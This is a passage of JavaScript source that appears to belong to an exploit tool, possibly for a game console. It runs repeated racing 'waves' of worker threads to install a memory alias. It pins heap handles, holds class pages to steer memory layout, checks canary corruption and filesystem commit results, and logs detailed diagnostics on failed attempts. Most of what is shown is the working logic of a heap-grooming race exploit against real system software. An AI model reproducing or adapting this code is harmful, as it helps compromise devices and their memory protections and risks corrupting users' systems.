                                (vmRun.error || "unknown"));
                        }

                        break;
                    }

                    const wave = vmRun.wave;

                    if (wave.started === expectedWorkers) {
                        wavesStarted++;
                    }

                    if (wave.created < expectedWorkers ||
                        wave.pinned < expectedWorkers ||
                        wave.started < expectedWorkers) {

                        const relCode = roleSendCode(waveData.frames, 9, sendIndices[9]);

                        closeReservationGroup(group,
                                              wave.created < expectedWorkers ||
                                relCode !== 0, pktBuf);
                        seriesMember = null;
                        seriesOuterOpen = false;

                        if (wave.created === expectedWorkers &&
                            wave.pinned < expectedWorkers) {
                            stepHardFailure = "worker-pinning-failed";
                        } else {
                            stepHardFailure = "worker-start-failed";
                        }

                        noteCopyFailure(stepHardFailure);
                        workerStateSafe = wave.workerStateSafe === true;
                        allStepsOk = false; break;
                    }

                    if (wave.joined < expectedWorkers) {
                        workerStateSafe = false;
                        closeReservationGroup(group, true, pktBuf);
                        seriesMember = null;
                        seriesOuterOpen = false;
                        stepHardFailure = "worker-join-failed";
                        noteCopyFailure(stepHardFailure);
                        allStepsOk = false; break;
                    }

                    wavesJoined++;

                    const wResult = helpers.analyzeWave(wave, waveData, group, createPinThisWave,
                                                        {...analysis, pinHandle, pinFirstWaveQualified,
                                                            renamePathBuffers, renameInputBefore,
                                                            sendIndices: sendIndices});
                    pinHandle = wResult.pinHandle;
                    pinFirstWaveQualified = wResult.pinFirstWaveQualified;

                    const releaseWasSent = roleSendCode(waveData.frames, 9, sendIndices[9]) === 0;

                    closeReservationGroup(group, !releaseWasSent, pktBuf);
                    seriesMember = null;
                    seriesOuterOpen = false;

                    copyWavesTotal++;
                    stepWaves++;
                    stepLastState = wResult.counterVector?.after || stepLastState;
                    copyEndState = wResult.counterVector?.after || copyEndState;
                    trackRange(stepMarginRange, wResult.marginUsRaw);

                    /*
                     * A Commit that did not return 0 leaves the 3 MiB dirty write
                     * outstanding. Rewriting the file for another attempt would push
                     * the save past its dirty cap and can poison the FS session until
                     * reboot, so this ends the whole alias instead of retrying.
                     */
                    if (wResult.commitResult !== 0) {
                        stepHardFailure = "commit-not-confirmed";
                        noteCopyFailure(stepHardFailure);
                        allStepsOk = false;
                        break;
                    }

                    /*
                     * A pin that answered but missed its window or its allocation
                     * cost cannot anchor the heap for the next wave. Close it and
                     * let the next copy wave create a fresh one; retrying waves on
                     * an unqualified handle would fail pin-1st forever.
                     */
                    if (createPinThisWave && !pinFirstWaveQualified && pinHandle) {
                        closeHandle(pinHandle);
                        pinHandle = 0;
                    }

                    if (!wResult.window) {
                        recordGateRejections(stepGateFailures, stepShapeMissing, wResult);
                    }

                    recordPathReplyFailures(stepPathReplyFailures,
                                            wResult.pathReplyResults || {});
                    recordSendFailures(stepSendFailures, wResult.sendCodes, config);

                    const accepted = wResult.window &&
                        wResult.triggerCanonical === config.EXPECTED_COPY_TRIGGER &&
                        wResult.preReleaseUsed !== null &&
                        wResult.preReleaseUsed >= config.FIELD_MINIMUM_CACHE_HELD &&
                        wResult.blockingPaths.length === 0;

                    if (wResult.canaryFlipped) {
                        canaryFlipWaves++;
                    }

                    if (wResult.canaryTypeChanged) {
                        canaryTypeFlipWaves++;
                    }

                    if (wResult.canaryReadFailed) {
                        canaryReadFailWaves++;
                    }

                    if (!accepted) {
                        if (!wResult.window) {
                            stepWindowFail++;
                            noteCopyFailure("window-not-qualified");
                        } else if (wResult.preReleaseUsed === null ||
                                 wResult.preReleaseUsed < config.FIELD_MINIMUM_CACHE_HELD) {
                            stepPreLow++;
                            noteCopyFailure("pre-release-below-minimum");
                            trackRange(stepCacheRange, wResult.preReleaseUsed);
                        } else if (wResult.triggerCanonical !== config.EXPECTED_COPY_TRIGGER) {
                            noteCopyFailure("trigger-mismatch");
                        } else if (wResult.blockingPaths.length > 0) {
                            stepPathMiss++;
                            noteCopyFailure("path-mismatch");
                        }
                    }

                    if (isVerboseLogging()) {
                        await verboseLog(formatWaveStateLine((stepIdx + 1) + "/" + steps.length, stepAttempts, accepted,
                                                             wResult.rejections, wResult.counterVector,
                                                             formatWaveOutcome(wResult)));
                    }

                    if (stepHardFailure) {
                        allStepsOk = false;
                        break;
                    }

                    if (!accepted && !stepProgressReported &&
                        stepAttempts >= stepProgressThreshold) {
                        if (isVerboseLogging()) {
                            await verboseLog("Memory alias diagnostics: copy step " +
                                (stepIdx + 1) + "/" + steps.length + " after " +
                                stepAttempts + " waves" + formatCopyWaveDiagnostics(stepGateFailures, stepShapeMissing,
                                                                                    stepMarginRange, stepCacheRange,
                                                                                    stepPathReplyFailures,
                                                                                    stepSendFailures) + " · rejects: window=" + stepWindowFail +
                                ", cache=" + stepPreLow + ", changed-path=" +
                                stepPathMiss + formatStepState(stepLastState) + ".");
                        }

                        stepProgressReported = true;
                    }

                    if (accepted) {
                        acceptedResult = wResult;
                        candidateCacheNeedsRetirement = true;
                        stepConfirmed = true;
                    }

                    /*
                     * A wave blocks the JS thread for its whole duration. Yielding
                     * between waves lets controller input and the log scroller run.
                     */
                    await waitMs(0);

                    if (shouldStop?.()) {
                        stoppedByUser = true;
                        copyFailureReason = "stopped-by-user";
                    }

                    if (stepConfirmed || stoppedByUser) {
                        break;
                    }
                }

                if (stoppedByUser && !stepConfirmed) {
                    allStepsOk = false;

                    if (isVerboseLogging()) {
                        await verboseLog("Memory alias stopped during step " +
                            (stepIdx + 1) + "/" + steps.length + " after " +
                            stepAttempts + " waves.");
                    }

                    break;
                }

                if (!allStepsOk || !stepConfirmed) {
                    let stepFailureReason = stepHardFailure || "";

                    if (!stepFailureReason && stepWindowFail) {
                        stepFailureReason = "window-not-qualified";
                    } else if (!stepFailureReason && stepPreLow) {
                        stepFailureReason = "pre-release-below-minimum";
                    } else if (!stepFailureReason && stepPathMiss) {
                        stepFailureReason = "path-mismatch";
                    } else if (!stepFailureReason) {
                        stepFailureReason = "copy-attempts-exhausted";
                    }

                    if (!stepHardFailure) {
                        noteCopyFailure("copy-attempts-exhausted");
                    }

                    copyFailureReason = stepFailureReason;
                    copyStepFailures.push({step: stepIdx + 1,
                        attempts: stepAttempts, groupAttempts: stepGroupAttempts,
                        windowRejects: stepWindowFail,
                        preReleaseRejects: stepPreLow, pathMismatches: stepPathMiss,
                        reason: stepFailureReason});

                    if (isVerboseLogging()) {
                        await verboseLog("Memory alias step " +
                            (stepIdx + 1) + "/" + steps.length + " rejected after " + stepWaves + " waves: window=" +
                            stepWindowFail + ", cache=" + stepPreLow + ", changed-path=" + stepPathMiss +
                            formatCopyWaveDiagnostics(stepGateFailures,
                                                      stepShapeMissing, stepMarginRange, stepCacheRange,
                                                      stepPathReplyFailures,
                                                      stepSendFailures) +
                            (stepGroupAttempts > stepAttempts ? " · group-attempts=" + stepGroupAttempts : "") +
                            formatStepState(stepLastState) + ".");
                    }

                    allStepsOk = false; break;
                }

                copyStepsCompleted++;

                if (isVerboseLogging()) {
                    await verboseLog("Memory alias step " +
                        (stepIdx + 1) + "/" + steps.length + " accepted after " +
                        stepAttempts + " waves" + formatAcceptedCopyWaveDetails(acceptedResult) +
                        (stepGroupAttempts > stepAttempts ? " · group-attempts=" + stepGroupAttempts : "") +
                        formatCopyStepRejections(stepAttempts, stepGateFailures,
                                                 stepShapeMissing, stepPathReplyFailures) + ".");
                }

                if (stoppedByUser) {
                    allStepsOk = false;
                    break;
                }
            }

            if (shouldStop?.()) {
                stoppedByUser = true;
                copyFailureReason = "stopped-by-user";
            }

            aliasInstalled = allStepsOk && !stoppedByUser;
        }

        closeSeriesFactory();
    }

    /*
     * Keep the copy bag's analysis current: later address waves read the pin
     * handle from it, and the caller owns the handle for cleanup.
     */
    analysis.pinHandle = pinHandle;
    analysis.pinFirstWaveQualified = pinFirstWaveQualified;

    /*
     * A successful alias hands its held pages to the caller: the address-header copies run during
     * discovery and need the geometry those pages create. Releasing here would give them one more
     * page in the run, which moves the descriptor array by 0x1000 (ALIAS-46).
     */
    const classPageBurstsHeld = classPageBursts.length;
    let heldBursts = [];

    if (aliasInstalled && !stoppedByUser) {
        heldBursts = classPageBursts;
    } else {
        const released = releaseClassPageBursts(classPageBursts, pktBuf);

        for (let index = 0; index < released.transports.length; index++) {
            if (released.transports[index] !== 0) {
                if (isVerboseLogging()) {
                    await verboseLog("CLASS PAGE: release " + String(index + 1) +
                        " transport=0x" + hex32(released.transports[index]));
                }
            }
        }
    }

    classPageBursts = [];

    return {ok: true, aliasInstalled, candidateCacheNeedsRetirement,
        copyStepsCompleted, copyStepsExpected, copyWavesTotal, canaryFlipWaves,
        canaryTypeFlipWaves, canaryReadFailWaves,
        copyEndState, copyFailureReason, heldBursts,
        classPageBurstTarget: burstTarget, classPageBurstsHeld,
        copyFailureCounts, copyStepFailures, wavesJoined, wavesStarted, copyGroupDelta,
        workerStateSafe, stoppedByUser, pinHandle, pinFirstWaveQualified,
        primeHex: primeHex};
}

/** Tally the gates and the overlap roles a rejected wave missed. */
function recordGateRejections(gateFailures, shapeMissing, result) {
    let rejectedGates = [];

    if (Array.isArray(result.rejections)) {
        rejectedGates = result.rejections;
    }

    if (!rejectedGates.length) {
        gateFailures["window-unqualified"] =
            (gateFailures["window-unqualified"] || 0) + 1;
    }

    for (let gateIndex = 0; gateIndex < rejectedGates.length; gateIndex++) {
        const gateName = rejectedGates[gateIndex];
        gateFailures[gateName] = (gateFailures[gateName] || 0) + 1;
    }

    if (rejectedGates.indexOf("shape") >= 0) {
        for (let missingIndex = 0;
            missingIndex < (result.shapeMissing || []).length; missingIndex++) {
            const missingRole = result.shapeMissing[missingIndex];
            shapeMissing[missingRole] = (shapeMissing[missingRole] || 0) + 1;
        }
    }
}

/**
 * Tally the path replies that came back as anything other than 0x202. A copy
 * wave may only see "path not found", so every other reply means a path already
 * exists.
 */
function recordPathReplyFailures(pathReplyFailures, pathReplies) {
    /*
     * Read the labels from the wave itself: a plan can lend a path slot to the dose, and a
     * fixed list would silently drop that role from the diagnostics.
     */
    const pathRoles = Object.keys(pathReplies || {});

    for (let roleIndex = 0; roleIndex < pathRoles.length; roleIndex++) {
        const pathRole = pathRoles[roleIndex];
        const pathCode = pathReplies[pathRole];

        if (pathCode == null) {
            continue;
        }

        const pathRaw = Number(pathCode) >>> 0;
        let pathCanonical;

        if (pathRaw === 0xFFFFFFFF) {
            pathCanonical = pathRaw;
        } else {
            pathCanonical = pathRaw & 0x3FFFFF;
        }

        if (pathCanonical === 0x202) {
            continue;
        }

        const failureKey = pathRole + "/0x" + pathCanonical.toString(16);

        if (!pathReplyFailures[failureKey]) {
            pathReplyFailures[failureKey] = {count: 0, rawExample: pathRaw};
        }

        pathReplyFailures[failureKey].count++;
    }
}

/*
 * Tally the roles whose SEND did not return 0. A transport failure on one role explains a
 * whole rejected wave, and the label plus the raw code is the only way to tell a scheduling
 * loss from a bad packet without another run.
 */
function recordSendFailures(sendFailures, sendCodes, config) {
    if (!Array.isArray(sendCodes)) {
        return;
    }

    for (const role of config.workerRoles) {
        const code = sendCodes[role];

        if (code === 0 || code == null) {
            continue;
        }

        const raw = Number(code) >>> 0;
        const key = (config.roleLabels[role] || String(role)) + "/0x" + raw.toString(16);

        sendFailures[key] = (sendFailures[key] || 0) + 1;
    }
}

function trackRange(range, value) {
    if (!Number.isFinite(value)) {
        return;
    }

    if (range.min === null || value < range.min) {
        range.min = value;
    }

    if (range.max === null || value > range.max) {
        range.max = value;
    }
}

function hasCacheAliasPrerequisites(workerStateSafe, candidateHandle,
                                    primeReady, stoppedByUser) {
    return workerStateSafe && candidateHandle && primeReady && !stoppedByUser;
}

function formatAcceptedCopyWaveDetails(result) {
    let details = "";

    if (result?.margin != null) {
        details += " · margin=" + result.margin + "/300µs";
    }

    if (result?.preReleaseUsed != null) {
        details += " · cache=0x" + Number(result.preReleaseUsed).toString(16);
    }

    /*
     * What the filesystem returned for the copied path. The gates only judge the
     * wave around it, so this code is the one fact that separates "the copy landed
     * somewhere else" from "the copy never ran": without it a run where every path
     * was refused still reports seven accepted steps.
     */
    if (result?.triggerCanonical != null) {
        details += " · trigger=0x" + Number(result.triggerCanonical).toString(16);
    }

    return details + formatStepState(result?.counterVector?.after);
}

/**
 * Why the waves this step did not use were thrown away. The copy plan loses about half its waves
 * to rejects, and the gate counters are already collected per step, so the reason is free to
 * show on one short line.
 */
function formatCopyStepRejections(attempts, gateFailures, shapeMissing, pathReplyFailures) {
    const parts = [];
    const gates = Object.keys(gateFailures || {}).sort((a, b) =>
        gateFailures[b] - gateFailures[a]);

    if (gates.length) {
        const shown = gates.slice(0, 3).map(key =>
            key + "=" + gateFailures[key]);

        if (gates.length > shown.length) {
            shown.push("+" + (gates.length - shown.length));
        }

        parts.push(shown.join(", "));
    }

    const missing = Object.keys(shapeMissing || {}).sort((a, b) =>
        shapeMissing[b] - shapeMissing[a]);

    if (missing.length) {
        parts.push("overlap-missing:" + missing.slice(0, 2).join("/"));
    }

    let pathReplies = 0;

    for (const key of Object.keys(pathReplyFailures || {})) {
        pathReplies += pathReplyFailures[key].count || 0;
    }

    if (pathReplies) {
        parts.push("path-replies=" + pathReplies);
    }

    if (!parts.length) {
        return "";
    }

    return " · rejected=" + Math.max(0, attempts - 1) + ": " + parts.join(", ");
}

function formatCopyWaveDiagnostics(gateFailures, shapeMissing, marginRange,
                                   cacheRange, pathReplyFailures, sendFailures) {
    const parts = [];
    const gates = Object.keys(gateFailures || {}).sort((a, b) =>
        gateFailures[b] - gateFailures[a]);

    if (gates.length) {
        const shown = gates.slice(0, 5).map(key =>
            key + "=" + gateFailures[key]);

        if (gates.length > shown.length) {
            shown.push("+" + (gates.length - shown.length) + " other gates");
        }

        parts.push("gate rejects: " + shown.join(", "));
    }

    const missing = Object.keys(shapeMissing || {}).sort((a, b) =>
        shapeMissing[b] - shapeMissing[a]);

    if (missing.length) {
        const shown = missing.slice(0, 4).map(role =>
            role + "=" + shapeMissing[role]);

        if (missing.length > shown.length) {
            shown.push("+" + (missing.length - shown.length) + " roles");
        }

        parts.push("overlap missing: " + shown.join(", "));
    }

    if (marginRange.min !== null && marginRange.max !== null) {
        parts.push("margin=" + marginRange.min.toFixed(0) + ".." +
            marginRange.max.toFixed(0) + "µs");
    }

    if (cacheRange.min !== null && cacheRange.max !== null) {
        parts.push("low cache hold=0x" + cacheRange.min.toString(16) + "..0x" + cacheRange.max.toString(16));
    }

    const pathReplies = Object.keys(pathReplyFailures || {}).sort((a, b) =>
        pathReplyFailures[b].count - pathReplyFailures[a].count);

    const sendKeys = Object.keys(sendFailures || {}).sort((a, b) =>
        sendFailures[b] - sendFailures[a]);

    if (sendKeys.length) {
        const shown = sendKeys.slice(0, 5).map(key => key + "=" + sendFailures[key]);

        parts.push("send failures: " + shown.join(", "));
    }

    if (pathReplies.length) {
        const shown = pathReplies.slice(0, 5).map(key => {
            const stats = pathReplyFailures[key];
            let rawExample = "unknown";

            if (stats.rawExample != null) {
                rawExample = "0x" + stats.rawExample.toString(16);
            }

            return key + "=" + stats.count + " (raw " + rawExample + ")";
        });

        if (pathReplies.length > shown.length) {
            shown.push("+" + (pathReplies.length - shown.length) + " other replies");
        }

        parts.push("non-202 path replies: " + shown.join(", "));
    }

    if (!parts.length) {
        return "";
    }

    return " · " + parts.join(" · ");
}
